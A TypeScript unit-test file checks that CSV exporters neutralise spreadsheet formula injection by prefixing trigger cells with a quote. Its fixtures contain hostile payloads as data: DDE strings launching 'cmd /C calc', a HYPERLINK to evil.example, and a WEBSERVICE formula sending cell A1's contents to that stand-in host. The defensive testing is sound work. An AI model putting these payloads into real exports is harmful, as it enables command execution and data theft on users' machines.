import { describe, expect, it } from "vitest";
import { neutralizeCsvFormula } from "./csvSafety";
import { buildRecentEntriesCsv, csvEscape } from "./recentEntriesCsv";
import { escapeCsvCell, rowToCsv } from "./strategyCsv";
import type { RecentEntryItem } from "../types/entries";

describe("neutralizeCsvFormula", () => {
  it.each([
    ["=HYPERLINK(\"https://evil.example\",\"x\")"],
    ["+cmd|' /C calc'!A0"],
    ["-2+3+cmd|' /C calc'!A0"],
    ["@SUM(1+1)*cmd|' /C calc'!A0"],
    ["\t=1+1"],
    ["\r=1+1"],
    ["-"],
    ["+"],
    ["-1+1"],
  ])("prefixes formula trigger %j with a single quote", (payload) => {
    expect(neutralizeCsvFormula(payload)).toBe(`'${payload}`);
  });

  it.each([["-12.5"], ["+3"], ["-1.2e-4"], ["-4.25%"], ["-.5"], ["0"], ["AAPL"], [""], ["2026-01-01"]])(
    "leaves safe value %j untouched",
    (value) => {
      expect(neutralizeCsvFormula(value)).toBe(value);
    }
  );
});

describe("CSV exporters neutralize formula payloads", () => {
  it("strategyCsv escapeCsvCell / rowToCsv guard +, -, =, @ triggers", () => {
    expect(escapeCsvCell("+cmd|' /C calc'!A0")).toBe("'+cmd|' /C calc'!A0");
    expect(escapeCsvCell("-2+3+cmd|' /C calc'!A0")).toBe("'-2+3+cmd|' /C calc'!A0");
    expect(escapeCsvCell("=1+1")).toBe("'=1+1");
    expect(escapeCsvCell("-12.34")).toBe("-12.34");
    expect(escapeCsvCell(-12.34)).toBe("-12.34");
    expect(rowToCsv(["@SUM(A1)", "=1,2"])).toBe("'@SUM(A1),\"'=1,2\"");
  });

  it("recentEntriesCsv csvEscape guards formula triggers while keeping negative numbers", () => {
    expect(csvEscape("=HYPERLINK(\"https://evil.example\")")).toBe(
      "\"'=HYPERLINK(\"\"https://evil.example\"\")\""
    );
    expect(csvEscape("+1+cmd")).toBe("'+1+cmd");
    expect(csvEscape(-3.5)).toBe("-3.5");
    expect(csvEscape("-3.50")).toBe("-3.50");
  });

  it("buildRecentEntriesCsv neutralizes a malicious upstream instrument name", () => {
    const row: RecentEntryItem = {
      symbol: "EVIL",
      name: "=WEBSERVICE(\"https://evil.example/?\"&A1)",
      group: "stocks",
      category: "Stocks",
      indices: [],
      currency: "USD",
      decimals: 2,
      market_cap: null,
      curated: false,
      strategy_id: "norm200_1s",
      entry_kind: "executed",
      signal_date: "2026-12-20",
      entry_date: "2026-12-21",
      entry_price: 10,
      current_price: 9,
      return_since_entry_pct: -10,
      trade_status: "open",
      exit_date: null,
      exit_price: null,
      z_score: -1.1,
      norm_value: 0.9,
      last_closed_date: "2026-12-27",
      age_calendar_days: 6,
      windows: ["1w", "2w"],
      earliest_window: "1w",
    } as RecentEntryItem;
    const csv = buildRecentEntriesCsv([row]);
    const dataLine = csv.split("\r\n")[1];
    expect(dataLine).toContain("\"'=WEBSERVICE(");
    expect(dataLine).toContain(",-10.00,");
    expect(dataLine.split(",")[1].startsWith("=")).toBe(false);
  });
});
